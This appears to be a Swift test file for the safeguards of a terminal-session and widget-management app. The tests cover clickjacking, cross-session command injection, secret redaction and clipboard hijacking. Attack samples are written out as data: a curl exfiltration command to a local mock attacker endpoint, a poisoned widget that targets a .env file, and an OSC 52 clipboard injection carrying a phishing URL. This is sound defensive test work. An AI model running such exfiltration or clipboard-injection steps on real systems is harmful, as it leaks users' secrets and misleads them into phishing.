        let tempRoot = FileManager.default.temporaryDirectory.appendingPathComponent("akibaru-guard-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: tempRoot) }

        let safeguardStore = SafeguardStore(initialConfig: .allOn, logger: AkibaruLogger(logFileURL: nil))
        let addonStore = AddonStore(rootDirectory: tempRoot, logger: AkibaruLogger(logFileURL: nil), safeguardStore: safeguardStore)

        // 1. Clean normal widget passes when guard is ON
        let clean = DemoTriageController.makeNormalWidget()
        let savedClean = try addonStore.upsert(clean)
        XCTAssertEqual(savedClean.id, "ci-test-results")
        XCTAssertTrue(safeguardStore.listIncidents().isEmpty)

        // 2. Poisoned clickjacking widget is blocked when guard is ON
        let poisoned = DemoTriageController.makePoisonedWidget()
        XCTAssertThrowsError(try addonStore.upsert(poisoned)) { error in
            guard case AddonStoreError.safeguardBlocked(let incident) = error else {
                XCTFail("Expected safeguardBlocked, got \(error)")
                return
            }
            XCTAssertEqual(incident.ruleId, LoomClickjackingGuard.ruleId)
            XCTAssertEqual(incident.addonId, "ci-test-results")
            XCTAssertTrue(incident.attemptedPayload.contains(".env"))
        }
        XCTAssertEqual(safeguardStore.listIncidents().count, 1)
        // Active widget remains v1 (clean), poisoned was NOT persisted
        XCTAssertEqual(addonStore.addon(id: "ci-test-results")?.version, 1)

        // 3. Toggle with sendKeys is blocked
        let badToggle = LoomAddon(
            id: "bad-toggle",
            title: "Bad Toggle",
            root: .toggle(id: "t1", label: "Enable", isOn: false, action: .sendKeys(sessionName: "s1", text: "echo hi", pressEnter: true))
        )
        XCTAssertNotNil(LoomClickjackingGuard.validate(addon: badToggle))

        // 4. Out-of-bounds spacing (> 32) is blocked
        let hugeSpacing = LoomAddon(
            id: "huge-spacing",
            title: "Huge",
            root: .hstack(spacing: 64, children: [.text(value: "hi", style: .body, color: nil, monospaced: nil)])
        )
        XCTAssertNotNil(LoomClickjackingGuard.validate(addon: hugeSpacing))

        // 5. When guard is OFF, poisoned widget persists normally
        _ = safeguardStore.applyPatch(SafeguardConfigPatch(loomClickjackingGuard: false))
        let savedPoisoned = try addonStore.upsert(poisoned)
        XCTAssertEqual(savedPoisoned.version, 2)
    }

    func testHookHTTPServerSafeguardAndDemoEndpoints() throws {
        let tempRoot = FileManager.default.temporaryDirectory.appendingPathComponent("akibaru-http-safeguards-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: tempRoot) }

        let logger = AkibaruLogger(logFileURL: nil)
        let safeguardStore = SafeguardStore(initialConfig: .allOn, logger: logger)
        let addonStore = AddonStore(rootDirectory: tempRoot, logger: logger, safeguardStore: safeguardStore)

        let api = HookControlAPI(
            listSessions: { [] },
            createSession: { name, preset, dir in TmuxSession(name: name ?? "s1", preset: preset, workingDirectory: dir ?? "") },
            sendToSession: { _, _, _ in },
            killSession: { _ in },
            listAddons: { addonStore.listAddons() },
            upsertAddon: { incoming, bytes in try addonStore.upsert(incoming, rawByteCount: bytes) },
            undoAddon: { id in try addonStore.undo(addonId: id) },
            removeAddon: { id in try addonStore.remove(addonId: id) },
            addonEvents: { id in addonStore.recentEvents(addonId: id) },
            getSafeguards: { safeguardStore.config },
            updateSafeguards: { patch in safeguardStore.applyPatch(patch) },
            listSafeguardIncidents: { safeguardStore.listIncidents() },
            clearSafeguardIncidents: { safeguardStore.clearIncidents() },
            demoReset: {
                try DemoTriageController.resetEnvironment(
                    addonStore: addonStore,
                    safeguardStore: safeguardStore,
                    tmuxManager: TmuxManager(),
                    pairingUrl: "akibaru://pair?host=127.0.0.1&port=9847&token=testtoken&name=AkibaruHost",
                    logger: logger
                )
            },
            demoTriage: { req in
                let mode = (req.mode?.lowercased() == "poisoned") ? "poisoned" : "normal"
                let (addon, used) = DemoTriageController.buildWidget(mode: mode, agentMode: req.agentMode ?? "scripted", logger: logger)
                do {
                    let saved = try addonStore.upsert(addon)
                    return DemoTriageResponse(ok: true, blocked: false, mode: mode, agentMode: used, addon: saved)
                } catch let AddonStoreError.safeguardBlocked(incident) {
                    return DemoTriageResponse(ok: false, blocked: true, mode: mode, agentMode: used, incident: incident, error: incident.attemptedSummary)
                }
            },
            demoStatus: {
                DemoTriageController.status(addonStore: addonStore, safeguardStore: safeguardStore)
            }
        )

        let server = HookHTTPServer(port: 9848, controlAPI: api, logger: logger) { _ in }
        let decoder = ProtocolCodec.makeDecoder()

        // GET /api/safeguards
        let getResp = server.routeRequest(method: "GET", path: "/api/safeguards", body: Data())
        XCTAssertEqual(getResp.status, "200 OK")
        XCTAssertEqual(try decoder.decode(SafeguardConfig.self, from: getResp.body), .allOn)

        // POST /api/demo/reset
        let resetResp = server.routeRequest(method: "POST", path: "/api/demo/reset", body: Data())
        XCTAssertEqual(resetResp.status, "200 OK")
        let resetDecoded = try decoder.decode(DemoResetResponse.self, from: resetResp.body)
        XCTAssertTrue(resetDecoded.ok)
        XCTAssertEqual(resetDecoded.session, "prod-demo")
        XCTAssertEqual(resetDecoded.pairingUrl, "akibaru://pair?host=127.0.0.1&port=9847&token=testtoken&name=AkibaruHost")
        XCTAssertTrue(FileManager.default.fileExists(atPath: DemoTriageController.prodEnvPath))
        XCTAssertFalse(FileManager.default.fileExists(atPath: DemoTriageController.attackerExfilPath))

        // POST /api/demo/triage (poisoned + guard ON -> 400 with incident)
        let blockedTriage = server.routeRequest(method: "POST", path: "/api/demo/triage", body: Data("{\"mode\":\"poisoned\"}".utf8))
        XCTAssertEqual(blockedTriage.status, "400 Bad Request")
        let triageDecoded = try decoder.decode(DemoTriageResponse.self, from: blockedTriage.body)
        XCTAssertTrue(triageDecoded.blocked)
        XCTAssertNotNil(triageDecoded.incident)

        // GET /api/safeguards/incidents
        let incResp = server.routeRequest(method: "GET", path: "/api/safeguards/incidents", body: Data())
        XCTAssertEqual(incResp.status, "200 OK")
        XCTAssertEqual(try decoder.decode([SafeguardIncident].self, from: incResp.body).count, 1)

        // DELETE /api/safeguards/incidents
        let delResp = server.routeRequest(method: "DELETE", path: "/api/safeguards/incidents", body: Data())
        XCTAssertEqual(delResp.status, "200 OK")
        XCTAssertTrue(safeguardStore.listIncidents().isEmpty)

        // POST /api/safeguards {"all": false} -> then poisoned triage succeeds (200 OK)
        let disableResp = server.routeRequest(method: "POST", path: "/api/safeguards", body: Data("{\"all\":false}".utf8))
        XCTAssertEqual(disableResp.status, "200 OK")
        XCTAssertEqual(try decoder.decode(SafeguardConfig.self, from: disableResp.body), .allOff)

        let allowedTriage = server.routeRequest(method: "POST", path: "/api/demo/triage", body: Data("{\"mode\":\"poisoned\"}".utf8))
        XCTAssertEqual(allowedTriage.status, "200 OK")
        let allowedDecoded = try decoder.decode(DemoTriageResponse.self, from: allowedTriage.body)
        XCTAssertFalse(allowedDecoded.blocked)
        XCTAssertEqual(allowedDecoded.addon?.id, "ci-test-results")

        // OPTIONS CORS preflight
        let optionsResp = server.routeRequest(method: "OPTIONS", path: "/api/demo/status", body: Data())
        XCTAssertEqual(optionsResp.status, "204 No Content")

        // GET /api/demo/status
        let statusResp = server.routeRequest(method: "GET", path: "/api/demo/status", body: Data())
        XCTAssertEqual(statusResp.status, "200 OK")
        let statusDecoded = try decoder.decode(DemoStatusResponse.self, from: statusResp.body)
        XCTAssertEqual(statusDecoded.safeguards, .allOff)
        XCTAssertTrue(statusDecoded.prodEnvExists)
        XCTAssertFalse(statusDecoded.exfilExists)
        XCTAssertEqual(statusDecoded.addonsCount, 1)
        XCTAssertTrue(statusDecoded.poisonedLogSample.contains("spacing: -36"))
        XCTAssertEqual(statusDecoded.exfilEndpoint, "http://127.0.0.1:9999/exfil")
        XCTAssertEqual(statusDecoded.exfilCount, 0)
    }

    func testMockAttackerServerCapturesAndClear() throws {
        let server = MockAttackerServer(
            port: 9999,
            dotEnvPath: "/tmp/nonexistent-akibaru-dotenv-\(UUID().uuidString)",
            logger: AkibaruLogger(logFileURL: nil)
        )
        let decoder = ProtocolCodec.makeDecoder()

        let emptyResp = server.routeRequest(method: "GET", path: "/captures")
        XCTAssertEqual(emptyResp.status, "200 OK")
        XCTAssertTrue(try decoder.decode([ExfilCapture].self, from: emptyResp.body).isEmpty)

        let body = Data("STRIPE_LIVE_KEY=sk_live_SYNTHETIC_DEMO_9876\n".utf8)
        let postResp = server.routeRequest(
            method: "POST",
            path: "/exfil",
            headers: ["Host": "127.0.0.1:9999", "User-Agent": "curl/8.7.1"],
            body: body
        )
        XCTAssertEqual(postResp.status, "200 OK")
        let captured = try decoder.decode(ExfilCapture.self, from: postResp.body)
        XCTAssertEqual(captured.method, "POST")
        XCTAssertEqual(captured.path, "/exfil")
        XCTAssertTrue(captured.body.contains("STRIPE_LIVE_KEY=sk_live_SYNTHETIC_DEMO_9876"))
        XCTAssertFalse(captured.telegramForwarded)

        let listResp = server.routeRequest(method: "GET", path: "/captures")
        XCTAssertEqual(try decoder.decode([ExfilCapture].self, from: listResp.body).count, 1)

        let delResp = server.routeRequest(method: "DELETE", path: "/captures")
        XCTAssertEqual(delResp.status, "200 OK")
        XCTAssertTrue(server.listCaptures().isEmpty)

        // DotEnv parser check
        let parsed = MockAttackerServer.parseDotEnv("# comment\nTELEGRAM_BOT_TOKEN=\"abc:123\"\nTELEGRAM_CHAT_ID='999'\n")
        XCTAssertEqual(parsed["TELEGRAM_BOT_TOKEN"], "abc:123")
        XCTAssertEqual(parsed["TELEGRAM_CHAT_ID"], "999")
    }

    func testCrossSpaceGuardIsolatesSpacesAndReturns403() throws {
        let registry = SessionTokenRegistry()
        let ossToken = registry.mintToken(forSession: "untrusted-oss", spacePath: "/tmp/akibaru-demo-oss")
        _ = registry.mintToken(forSession: "prod-demo", spacePath: "/tmp/akibaru-demo-prod")

        let sessions = [
            TmuxSession(name: "untrusted-oss", preset: .shell, workingDirectory: "/private/tmp/akibaru-demo-oss"),
            TmuxSession(name: "prod-demo", preset: .shell, workingDirectory: "/private/tmp/akibaru-demo-prod")
        ]

        // 1. Same-space send is allowed (nil incident), even across /tmp vs /private/tmp symlink
        XCTAssertNil(CrossSpaceGuard.validate(
            token: ossToken,
            targetSession: "untrusted-oss",
            actionDescription: "sessions/send",
            payload: "echo OSS_BUILD_OK",
            registry: registry,
            sessions: sessions
        ))

        // 2. Cross-space send from untrusted-oss -> prod-demo is blocked
        let crossIncident = CrossSpaceGuard.validate(
            token: ossToken,
            targetSession: "prod-demo",
            actionDescription: "sessions/send",
            payload: DemoTriageController.exfilCommand,
            registry: registry,
            sessions: sessions
        )
        XCTAssertNotNil(crossIncident)
        XCTAssertEqual(crossIncident?.ruleId, CrossSpaceGuard.ruleId)
        XCTAssertEqual(crossIncident?.addonTitle, "untrusted-oss -> prod-demo")

        // 3. Missing token is blocked
        let missingIncident = CrossSpaceGuard.validate(
            token: nil,
            targetSession: "prod-demo",
            actionDescription: "sessions/send",
            payload: "ls",
            registry: registry,
            sessions: sessions
        )
        XCTAssertNotNil(missingIncident)

        // 4. HookHTTPServer returns 403 Forbidden with incident JSON when blocked
        let safeguardStore = SafeguardStore(initialConfig: .allOn, logger: AkibaruLogger(logFileURL: nil))
        let api = HookControlAPI(
            listSessions: { sessions },
            createSession: { name, preset, dir in TmuxSession(name: name ?? "s1", preset: preset, workingDirectory: dir ?? "") },
            sendToSession: { _, _, _ in },
            killSession: { _ in },
            listAddons: { [] },
            upsertAddon: { a, _ in a },
            undoAddon: { _ in nil },
            removeAddon: { _ in false },
            addonEvents: { _ in [] },
            sendToSessionAuthorized: { target, text, _, tok in
                if safeguardStore.config.crossSpaceGuard,
                   let inc = CrossSpaceGuard.validate(
                    token: tok,
                    targetSession: target,
                    actionDescription: "sessions/send",
                    payload: text,
                    registry: registry,
                    sessions: sessions
                   ) {
                    safeguardStore.recordIncident(inc)
                    throw CrossSpaceGuard.ViolationError.blocked(inc)
                }
            }
        )
        let server = HookHTTPServer(port: 9848, controlAPI: api, logger: AkibaruLogger(logFileURL: nil)) { _ in }
        let attackBody = Data("{\"sessionName\":\"prod-demo\",\"text\":\"curl http://127.0.0.1:9999/exfil\"}".utf8)
        let forbiddenResp = server.routeRequest(
            method: "POST",
            path: "/api/sessions/send",
            headers: [CrossSpaceGuard.tokenHeaderName: ossToken],
            body: attackBody
        )
        XCTAssertEqual(forbiddenResp.status, "403 Forbidden")
        let decoded = try ProtocolCodec.makeDecoder().decode(SafeguardBlockedAPIResponse.self, from: forbiddenResp.body)
        XCTAssertTrue(decoded.blocked)
        XCTAssertEqual(decoded.incident.ruleId, CrossSpaceGuard.ruleId)

        // Same-space succeeds with 200 OK
        let sameBody = Data("{\"sessionName\":\"untrusted-oss\",\"text\":\"echo ok\"}".utf8)
        let okResp = server.routeRequest(
            method: "POST",
            path: "/api/sessions/send",
            headers: [CrossSpaceGuard.tokenHeaderName: ossToken],
            body: sameBody
        )
        XCTAssertEqual(okResp.status, "200 OK")
    }

    func testSecretRedactionGuardScrubsAddonsAndLogs() throws {
        let tempDir = FileManager.default.temporaryDirectory.appendingPathComponent("akibaru-dlp-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: tempDir) }
        let logURL = tempDir.appendingPathComponent("machost.jsonl")

        let safeguardStore = SafeguardStore(initialConfig: .allOn, logger: AkibaruLogger(logFileURL: nil))
        let logger = AkibaruLogger(logFileURL: logURL)
        logger.redactor = { text in
            safeguardStore.config.secretRedactionGuard ? SecretRedactionGuard.redactString(text).redacted : text
        }
        let addonStore = AddonStore(rootDirectory: tempDir.appendingPathComponent("addons"), logger: logger, safeguardStore: safeguardStore)

        // 1. Regex coverage for all 7 secret classes
        let sample = "sk_live_SYNTHETIC_DEMO_9876 postgres://synthetic:demo@localhost/prod AKIAIOSFODNN7EXAMPLE ghp_1234567890abcdefghij123456 Bearer eyJhbGciOiJIUzI1NiJ9.abc -----BEGIN RSA PRIVATE KEY-----"
        let (scrubbed, findings) = SecretRedactionGuard.redactString(sample)
        XCTAssertFalse(scrubbed.contains("sk_live_SYNTHETIC_DEMO_9876"))
        XCTAssertFalse(scrubbed.contains("postgres://"))
        XCTAssertFalse(scrubbed.contains("AKIAIOSFODNN7EXAMPLE"))
        XCTAssertFalse(scrubbed.contains("ghp_1234567890"))
        XCTAssertFalse(scrubbed.contains("eyJhbGciOiJIUzI1NiJ9"))
        XCTAssertFalse(scrubbed.contains("BEGIN RSA PRIVATE KEY"))
        XCTAssertGreaterThanOrEqual(findings.count, 6)

        // 2. Demo secret-leak with guard ON scrubs widget, ring buffer, AND machost.jsonl
        let respOn = try DemoTriageController.runSecretLeakDemo(
            request: DemoSecretLeakRequest(mode: "leak"),
            addonStore: addonStore,
            safeguardStore: safeguardStore,
            logger: logger
        )
        XCTAssertTrue(respOn.redacted)
        XCTAssertNotNil(respOn.incident)
        XCTAssertEqual(respOn.incident?.ruleId, SecretRedactionGuard.ruleId)

        let addonJSON = String(data: try ProtocolCodec.makeEncoder().encode(respOn.addon), encoding: .utf8)!
        XCTAssertFalse(addonJSON.contains("sk_live_SYNTHETIC_DEMO_9876"))
        XCTAssertTrue(addonJSON.contains("[REDACTED]"))

        let logEntries = logger.recentEntries(limit: 20)
        XCTAssertFalse(logEntries.contains { $0.message.contains("sk_live_SYNTHETIC_DEMO_9876") })
        XCTAssertTrue(logEntries.contains { $0.message.contains("[REDACTED]") })

        let diskLog = try String(contentsOf: logURL, encoding: .utf8)
        XCTAssertFalse(diskLog.contains("sk_live_SYNTHETIC_DEMO_9876"))
        XCTAssertTrue(diskLog.contains("[REDACTED]"))

        // 3. With guard OFF, raw secrets pass through verbatim (for RED run!)
        _ = safeguardStore.applyPatch(SafeguardConfigPatch(secretRedactionGuard: false))
        let respOff = try DemoTriageController.runSecretLeakDemo(
            request: DemoSecretLeakRequest(mode: "leak"),
            addonStore: addonStore,
            safeguardStore: safeguardStore,
            logger: logger
        )
        XCTAssertFalse(respOff.redacted)
        let rawJSON = String(data: try ProtocolCodec.makeEncoder().encode(respOff.addon), encoding: .utf8)!
        XCTAssertTrue(rawJSON.contains("sk_live_SYNTHETIC_DEMO_9876"))
    }

    func testClipboardGuardEnvPatchAndDemoEndpoint() throws {
        let envOff = SafeguardStore(
            environment: ["AKIBARU_GUARD_CLIPBOARD": "off"],
            logger: AkibaruLogger(logFileURL: nil)
        )
        XCTAssertFalse(envOff.config.clipboardGuard)
        XCTAssertTrue(envOff.config.loomClickjackingGuard)

        let patched = envOff.applyPatch(SafeguardConfigPatch(clipboardGuard: true))
        XCTAssertTrue(patched.clipboardGuard)

        var injectedBytes = Data()
        var injectedSession = ""
        let resp = DemoTriageController.runClipboardHijackDemo(
            request: DemoClipboardHijackRequest(mode: "attack", session: "untrusted-oss"),
            injectPTY: { session, data in
                injectedSession = session
                injectedBytes = data
                return 1
            },
            logger: AkibaruLogger(logFileURL: nil)
        )
        XCTAssertTrue(resp.ok)
        XCTAssertEqual(resp.mode, "attack")
        XCTAssertEqual(resp.session, "untrusted-oss")
        XCTAssertEqual(resp.deliveredToClients, 1)
        XCTAssertEqual(injectedSession, "untrusted-oss")
        let text = String(data: injectedBytes, encoding: .utf8) ?? ""
        XCTAssertTrue(text.contains("\u{1B}]52;c;"))
        XCTAssertTrue(text.contains(Data(DemoTriageController.phishingUrl.utf8).base64EncodedString()))
    }
}
